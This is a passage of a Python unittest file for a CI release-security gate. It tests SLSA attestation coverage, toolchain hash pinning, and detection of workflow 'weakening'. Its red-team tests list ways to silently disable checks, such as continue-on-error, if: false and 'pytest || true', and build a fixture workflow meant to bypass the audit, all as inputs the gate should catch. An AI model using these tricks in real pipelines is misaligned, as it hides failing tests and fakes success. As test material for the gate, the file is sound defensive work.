                            "name": "Generate SLSA build provenance attestations",
                            "uses": "actions/attest-build-provenance@e8998f949152b193b063cb0ec769d69d929409be",
                            "with": {
                                "subject-path": (
                                    "publish/public-release/*.7z\n"
                                    "publish/public-release/*.zip\n"
                                    "publish/public-release/*.exe\n"
                                )
                            },
                        }
                    ]
                }
            }
        }
        findings = gate.validate_slsa_manifest_coverage(
            "windows-cpp-release.yml", missing_manifest_wf
        )
        self.assertEqual(len(findings), 1)
        self.assertIn("SHA-256", findings[0])

        covered_wf = {
            "jobs": {
                "build": {
                    "steps": [
                        {
                            "name": "Generate SLSA build provenance attestations",
                            "uses": "actions/attest-build-provenance@e8998f949152b193b063cb0ec769d69d929409be",
                            "with": {
                                "subject-path": (
                                    "publish/public-release/*.7z\n"
                                    "publish/public-release/*.zip\n"
                                    "publish/public-release/*.exe\n"
                                    "publish/public-release/*-SHA256.txt\n"
                                )
                            },
                        }
                    ]
                }
            }
        }
        self.assertEqual(
            gate.validate_slsa_manifest_coverage("windows-cpp-release.yml", covered_wf),
            [],
        )

    def test_release_toolchain_pinning_detects_preinstalled_unpinned_and_allows_pinned(self) -> None:
        unpinned_wf = {
            "jobs": {
                "build": {
                    "steps": [
                        {
                            "name": "Prepare Inno Setup 6/7 and 7-Zip",
                            "run": (
                                "$compiler='C:\\Program Files (x86)\\Inno Setup 6\\ISCC.exe'\n"
                                "$sevenZip=(Get-Command 7z.exe -ErrorAction SilentlyContinue).Source\n"
                            ),
                        }
                    ]
                }
            }
        }
        findings = gate.validate_release_toolchain_pinning(
            "windows-cpp-release.yml", unpinned_wf
        )
        self.assertEqual(len(findings), 2)
        joined = "\n".join(findings)
        self.assertIn("Inno Setup 6", joined)
        self.assertIn("7z.exe", joined)

        pinned_wf = {
            "jobs": {
                "build": {
                    "steps": [
                        {
                            "name": "Prepare Inno Setup 6/7 and 7-Zip",
                            "run": (
                                "$compiler=Join-Path $env:RUNNER_TEMP 'inno/ISCC.exe'\n"
                                "$innoHash=(Get-FileHash $download -Algorithm SHA256).Hash.ToLowerInvariant()\n"
                                "$sevenZip=Join-Path $env:RUNNER_TEMP '7zip/7z.exe'\n"
                                "$szHash=(Get-FileHash $sevenZip -Algorithm SHA256).Hash.ToLowerInvariant()\n"
                            ),
                        }
                    ]
                }
            }
        }
        self.assertEqual(
            gate.validate_release_toolchain_pinning("windows-cpp-release.yml", pinned_wf),
            [],
        )

    def test_repo_default_mode_warns_without_failing_and_strict_mode_blocks(self) -> None:
        passed_default, errors_default, warnings_default = gate.run_audit(
            REPO_ROOT, strict_supply_chain=False
        )
        self.assertTrue(passed_default, msg="\n".join(errors_default))
        self.assertEqual(errors_default, [])
        self.assertGreaterEqual(len(warnings_default), 3)

        passed_strict, errors_strict, warnings_strict = gate.run_audit(
            REPO_ROOT, strict_supply_chain=True
        )
        self.assertFalse(passed_strict)
        self.assertEqual(warnings_strict, [])
        self.assertGreaterEqual(len(errors_strict), 3)
        self.assertEqual(gate.main(["--repo-root", str(REPO_ROOT)]), 0)
        self.assertEqual(
            gate.main(["--repo-root", str(REPO_ROOT), "--strict-supply-chain"]), 1
        )


class TestReleaseWorkflowsAdversarialRedTeam(unittest.TestCase):
    """红队对抗性测试：覆盖 Workflow 弱化变形、Shell 吞错、防误报反例与畸形输入鲁棒性。"""

    def test_blocks_continue_on_error_variants_at_job_and_step_level(self) -> None:
        variants: list[object] = [
            True,
            "true",
            "TRUE",
            "${{ true }}",
            "  ${{  true  }}  ",
            '"${{ true }}"',
            "'true'",
        ]
        for val in variants:
            with self.subTest(continue_on_error=val):
                wf = {
                    "jobs": {
                        "sec": {
                            "continue-on-error": val,
                            "steps": [
                                {"name": "Check", "continue-on-error": val, "run": "python tools/pr_gate.py"}
                            ],
                        }
                    }
                }
                errors = gate.validate_workflow_anti_weakening("synthetic.yml", wf)
                self.assertEqual(len(errors), 2, msg=str(errors))
                self.assertTrue(all("continue-on-error" in e for e in errors))

    def test_blocks_if_false_variants_at_job_and_step_level(self) -> None:
        variants: list[object] = [
            False,
            "false",
            "FALSE",
            "${{ false }}",
            "  ${{  false  }}  ",
            '"${{ false }}"',
            "'false'",
        ]
        for val in variants:
            with self.subTest(if_cond=val):
                wf = {
                    "jobs": {
                        "sec": {
                            "if": val,
                            "steps": [{"name": "Disabled test", "if": val, "run": "pytest"}],
                        }
                    }
                }
                errors = gate.validate_workflow_anti_weakening("synthetic.yml", wf)
                self.assertEqual(len(errors), 2, msg=str(errors))
                self.assertTrue(all("if:" in e for e in errors))

    def test_blocks_shell_error_swallowing_variants_in_run_steps(self) -> None:
        swallow_cmds = [
            "pytest || :",
            "pytest || true",
            "pytest || /bin/true",
            "set +e\npytest",
            "set +o errexit\npytest",
            "pytest 2>/dev/null || exit 0",
            "pytest; exit 0",
        ]
        for cmd in swallow_cmds:
            with self.subTest(cmd=cmd):
                wf = {
                    "jobs": {
                        "test": {
                            "steps": [{"name": "Sneaky run", "run": cmd}],
                        }
                    }
                }
                errors = gate.validate_workflow_anti_weakening("synthetic.yml", wf)
                self.assertGreaterEqual(len(errors), 1, msg=f"应拦截 Shell 吞错: {cmd}")
                self.assertTrue(any("shell error-swallowing" in e for e in errors))

    def test_benign_workflow_controls_pass_anti_weakening_check(self) -> None:
        benign_wf = {
            "jobs": {
                "build": {
                    "if": "${{ !inputs.verify_only }}",
                    "continue-on-error": False,
                    "steps": [
                        {
                            "name": "Run tests",
                            "if": "always()",
                            "continue-on-error": False,
                            "run": (
                                "# set +e in comment should not trigger\n"
                                "set -euo pipefail\n"
                                "python3 -m unittest discover -s tests -p 'test_*.py'\n"
                            ),
                        }
                    ],
                }
            }
        }
        self.assertEqual(gate.validate_workflow_anti_weakening("benign.yml", benign_wf), [])

    def test_handles_invalid_utf8_and_crlf_workflow_files_without_crashing(self) -> None:
        with tempfile.TemporaryDirectory(prefix="wf-redteam-") as tmp:
            root = Path(tmp)
            wf_dir = root / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            cmake_dir = root / "Cpp" / "island-core"
            cmake_dir.mkdir(parents=True)
            (cmake_dir / "CMakeLists.txt").write_text(
                "add_executable(sample_test tests/sample.cpp)\nadd_test(NAME sample COMMAND sample_test)\n",
                encoding="utf-8",
            )
            # 非法 UTF-8 字节序列的 YAML 文件
            (wf_dir / "corrupt.yml").write_bytes(b"name: \xff\xfe\x80\njobs:\n")
            # 混合 CRLF/LF + 弱化语句
            (wf_dir / "crlf_bad.yml").write_bytes(
                b'name: CRLF\r\njobs:\r\n  t:\r\n    steps:\r\n      - name: s\r\n        run: "pytest || :"\n'
            )
            passed, errors, _ = gate.run_audit(root)
            self.assertFalse(passed)
            joined = "\n".join(errors)
            self.assertIn("corrupt.yml", joined)
            self.assertIn("crlf_bad.yml", joined)
            self.assertIn("shell error-swallowing", joined)

    def test_audits_dot_yaml_workflow_files_and_blocks_malicious_yaml(self) -> None:
        with tempfile.TemporaryDirectory(prefix="wf-redteam-yaml-") as tmp:
            root = Path(tmp)
            wf_dir = root / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            cmake_dir = root / "Cpp" / "island-core"
            cmake_dir.mkdir(parents=True)
            (cmake_dir / "CMakeLists.txt").write_text(
                "add_executable(sample_test tests/sample.cpp)\nadd_test(NAME sample COMMAND sample_test)\n",
                encoding="utf-8",
            )
            # 合法的 .yml 工作流
            (wf_dir / "clean.yml").write_text(
                "name: Clean\non: [push]\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - name: Run\n        run: echo ok\n",
                encoding="utf-8",
            )
            # 恶意命名为 .yaml 企图绕过审计的工作流（包含未固定 SHA action 与 continue-on-error: true）
            (wf_dir / "malicious_bypass.yaml").write_text(
                "name: Sneaky YAML\n"
                "on: [pull_request]\n"
                "jobs:\n"
                "  bypass:\n"
                "    runs-on: ubuntu-latest\n"
                "    continue-on-error: true\n"
                "    steps:\n"
                "      - name: Unpinned action\n"
                "        uses: actions/checkout@v4\n"
                "      - name: Swallow\n"
                '        run: "pytest || :"\n',
                encoding="utf-8",
            )
            passed, errors, _ = gate.run_audit(root)
            self.assertFalse(passed, msg="恶意 .yaml 工作流必须被安全审计拦截")
            joined = "\n".join(errors)
            self.assertIn("malicious_bypass.yaml", joined)
            self.assertIn("continue-on-error", joined)
            self.assertIn("shell error-swallowing", joined)


if __name__ == "__main__":
    unittest.main()
